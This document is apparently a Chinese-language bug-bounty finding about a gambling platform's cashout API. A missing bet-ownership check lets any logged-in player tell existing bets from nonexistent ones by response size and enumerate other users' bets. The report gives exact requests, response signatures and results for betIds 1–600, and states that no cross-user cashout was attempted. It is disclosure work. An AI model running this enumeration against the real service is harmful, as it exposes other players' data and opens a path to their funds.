# platform 系博彩平台 /api/bet/cashout/{betId}/submit 注单归属校验缺失 + betId 存在性/可兑现状态枚举 oracle

## 0. 结论与定级

- 缺陷：`betId` 存在后**不做 owner（注单归属）校验**即进入 cashout 可用性判断，产生两态可分 oracle：
  - 不存在 → `404 / 127B` `Bet %id% not found`
  - 存在 → `400 / 108B` `Bet cashout is not available`
- 影响：任意认证态普通玩家可枚举全站注单的**存在性**与**是否处于可兑现状态**，并为跨用户兑现保留前置通路。
- 未实测跨用户兑现（见 §7），按 **medium** 上报，不声称已取得他人资金。

## 1. 接口契约（从前端 bundle 取，不要猜）

前端 webpack 模块原文：

```js
let p = "api/bet/cashout/";
submitCashout(e) { return this.transport.post(`${p}${e.betId}/submit`, { currentAmount: e.currentAmount }) }
```

同一处 `cashout: { ClientConstructor: m, url: d.bJ.platform }` ⇒ 基址就是 platform 同源后端。

结论：该功能族只有一条写面

```
POST /api/bet/cashout/{数字betId}/submit
Content-Type: application/json
body: {"currentAmount": <x>}
```

旁路全部不存在（均回 66B 未路由兜底）：`POST /api/bet/cashout/submit`、`POST /api/bet/cashout/{id}/cancel`、`GET /api/bet/cashout/{id}`。

## 2. 前置条件

- 任意普通玩家有效会话：`Authorization: Bearer <JWT>` + `sid: <SID>`（自建账号即可，**无需** KYC、后台权限、代理权限）
- 直连同源后端：`requests(trust_env=False)` 或 `curl --noproxy '*'`
- 投递体一律用空 JSON `{}`：必然失败载荷，**不含任何可能触发真实兑现的金额**

## 3. 四态基线（先跑，排除假阴性）

| 探针 | 回显 | 含义 |
|---|---|---|
| 匿名 `POST /api/bet/cashout/999999999/submit {}` | 274B `{"apiErrorCode":32,"messages":["default_._platform_._user not authorized to perform this action, please login."]}` | 匿名被挡 |
| 会话 + 非数字 betId `abc` | 66B `{"status":"error","code":404}` | 数字路由约束，**路由未注册态** |
| 裸 `/api/bet/cashout/submit`、`/{id}/cancel`、`GET /{id}` | 均 66B 同构 | 该族只有一条路由 |
| 阴性对照 `GET /api/v2/__nope_xyz__` | 66B 同构 | **66B = 路由未注册**，不可当业务 404 读 |

## 4. 核心：不存在 vs 存在 两态可分

不存在：

```http
POST /api/bet/cashout/999999999/submit
Authorization: Bearer <own JWT>
sid: <own sid>
Content-Type: application/json

{}
```
```
404 | 127B
{"status":"fail","code":404,"message":"Bet %id% not found","data":{"message":"Bet %id% not found","params":{"id":"999999999"}}}
```

存在：

```http
POST /api/bet/cashout/1/submit
Authorization: Bearer <own JWT>
sid: <own sid>
Content-Type: application/json

{}
```
```
400 | 108B
{"status":"error","code":500,"message":"Bet cashout is not available","data":"Bet cashout is not available"}
```

⚠ 判读要点：HTTP 状态是 **400 但 body 里 code=500**，只看 HTTP 码会误判；两个分支靠 `message` 与字节数（127 vs 108）区分最稳。

**金额不参与前置**：对同一个不存在的 betId，`currentAmount` 取 `{}`（字段缺失）/ 无 body / `1` / `"1"` / `-1` / `0` / `null` / `1e9` 共 8 变体，全部 `404|127B` 逐字节同构。⇒ 不存在"先兑现、再校验金额/归属"的顺序。

## 5. 连续段全量（非抽样）

同一会话 A，对 `betId = 1..600` 逐条 POST，body 恒 `{}`：

```
600/600 全部 400 | 108B
归一化（剥离回显 id）后签名完全一致：dist = {'dca9ba0b': 600}
```

⇒ 1..600 是一段**真实连续自增段**，全部命中"存在"分支。

## 6. 归属判据（为什么这些不是本人注单）

同会话 A 的自证（全部为空 ⇒ 不可能持有任何注单）：

```bash
GET /api/v2/user/get-info
#   accounts[0] = {id: <uid>, currency: EUR, amount: 0.0, available_bonuses: 0.0,
#                  availableForWithdrawal: 0.0, casinoBonusSum: 0.0, sportsBonusSum: 0.0}
#   deductibleStake = 0.0

GET /api/v2/bet/history?from=2024-01-01&till=<+2y>     # items/bets = []
GET /api/v2/bet/history?dateFrom=...&dateTill=...      # 同上，两种参数式都空
GET /api/v2/user/freebets                              # totalCount = 0
GET /api/v2/user/freebets/active-list                  # items = []
GET /api/v2/user/riskfreebets/active-list              # items = []
GET /api/v3/user/bonuses/list                          # totalCount = 0
```

⇒ 会话 A 从未下注、余额 0、无任何免费注单，**不可能持有 betId 1..600 中任何一条**；这些均为他人注单，却被本会话正常读出"存在性 + 可兑现状态"。

## 7. 影响边界（诚实声明）

- 1..600 全部落在「not available」态（无可兑现样本），且资金链验证纪律禁止投递任何可能真实兑现他人注单的请求，因此**未实测跨用户兑现**，不宣称已取得他人资金。
- 本条按「注单归属校验缺失 + 他人注单存在性/可兑现状态枚举 oracle」上报，定 **medium**。
- 旁证：结算金额信任轴（`currentAmount` 篡改）无法实弹，因无自有注单；三条自助上分路结构性封死——`comp-points/exchange` 对 `type∈{casino,sport}×amount∈{1,50,100}` 恒返 `400|164B`「comp points rule rate is undefined」（空体/非法 type → `400|166B`「exchange type or amount is incorrect」），无汇率配置；`deposit-available` 仅 1 条需真实存款的 1DEP 红利（第三方 PSP，out-of-scope）。

## 8. 判据汇总 / 失败常见原因

| 现象 | 判读 |
|---|---|
| `404 / 127B` `Bet %id% not found` | betId 不存在 |
| `400 / 108B` `Bet cashout is not available` | betId 存在（归属校验缺失的证据） |
| `403/404` 含 "not your bet" 类文案 | 归属校验在位 ⇒ **本条不成立**，收手 |
| `2xx` | 该注单可兑现（可能属他人）⇒ **立即停手**，只计数不提交 |
| `66B {"status":"error","code":404}` | 路由未注册 / 路径写错 / 环境不同，不是注单不存在 |
| `274B apiErrorCode:32` | 会话头（Authorization / sid）没带上或已过期 |
| 任意 5xx 大体积 HTML | 被边缘/WAF 拦截或落到了别的 vhost，先做同源直连复核 |